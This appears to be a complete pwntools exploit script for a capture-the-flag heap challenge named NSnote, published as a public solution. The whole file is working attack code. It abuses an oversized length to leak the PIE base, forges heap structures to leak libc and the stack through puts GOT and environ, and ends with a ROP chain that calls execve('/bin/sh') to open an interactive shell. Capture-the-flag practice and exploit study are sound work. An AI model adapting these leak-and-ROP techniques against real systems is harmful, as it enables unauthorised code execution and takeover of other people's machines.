#!/usr/bin/env python3
# NSnote / AWDU —— 公开题解完整 exp（山警网络空间安全实验室）
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success(hex(x))
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './NSnote'
p = process(file_name)
# p = remote('HOST', PORT)
elf = ELF(file_name)
libc = elf.libc


def cd(choose):
    rt("option >\n")
    sl(str(choose))


def add(idx, size, content):
    cd(0)
    rt("enter index:\n")
    sl(str(idx))
    rt("enter read len:\n")
    sl(str(size))
    rt("content:\n")
    s(content)


def swap(idx1, idx2):
    cd(4)
    rt("enter index:\n")
    sl(str(idx1))
    rt("other index\n")
    sl(str(idx2))


def free(idx):
    cd(1)
    rt("enter index:\n")
    sl(str(idx))


def show(idx):
    cd(2)
    rt("enter index:\n")
    sl(str(idx))


def edit(idx, content):
    cd(3)
    rt("enter index:\n")
    sl(str(idx))
    rt("content:\n")
    s(content)


def debug():
    gdb.attach(p)
    pause()


def exp():
    n = 0x8000000000000000

    add(0, 0x100 + n, b'')

    show(0)
    rt(b'\x00' * 8)
    pie = ru(6) - 0x1220
    pr(pie)

    puts_got = elf.got['puts'] + pie
    addr = pie + 0x10040

    add(1, 0x20, b'a')
    add(2, 0x20, b'a')
    add(3, 0x20000, b'a')

    # 堆喷伪造结构
    edit(2, p64(0) + flat(0x1000, addr) * 100)

    sleep(0.5)

    pay = flat(addr + 0x100, addr + 0x118, addr + 0x130)
    pay = pay.ljust(0x100, b'a')
    pay += flat(0x8, puts_got, pie + 0x1220, 0x1000, addr)
    edit(1, pay)

    show(0)
    rt("content:\n")
    libc.address = ru(6) - libc.sym["puts"]
    pr(libc.address)
    sleep(1)
    if (libc.address >> 44) != 0x7:
        raise Exception("Bad libc leak")

    environ = libc.sym["environ"]
    pr(environ)
    pay = flat(addr + 0x100, addr + 0x118, addr + 0x130)
    pay = pay.ljust(0x100, b'a')
    pay += flat(0x8, environ, pie + 0x1220, 0x1000, addr)
    edit(1, pay)

    show(0)
    rt("content:\n")
    stack = ru(6) - 0x130
    pr(stack)

    pay = flat(addr + 0x100, addr + 0x118, addr + 0x130)
    pay = pay.ljust(0x100, b'a')
    pay += flat(0x100, stack)
    pay += b'/bin/sh\x00'
    edit(1, pay)

    rdi = libc.address + 0x0000000000102dea
    rax = libc.address + 0x00000000000d4f97
    rsi = libc.address + 0x0000000000053887
    syscall = libc.address + 0x00000000000255dd

    edit(0, flat(rax, 59, rdi, addr + 0x110, rsi, 0, syscall))

    cd(5)
    it()


if __name__ == '__main__':
    exp()
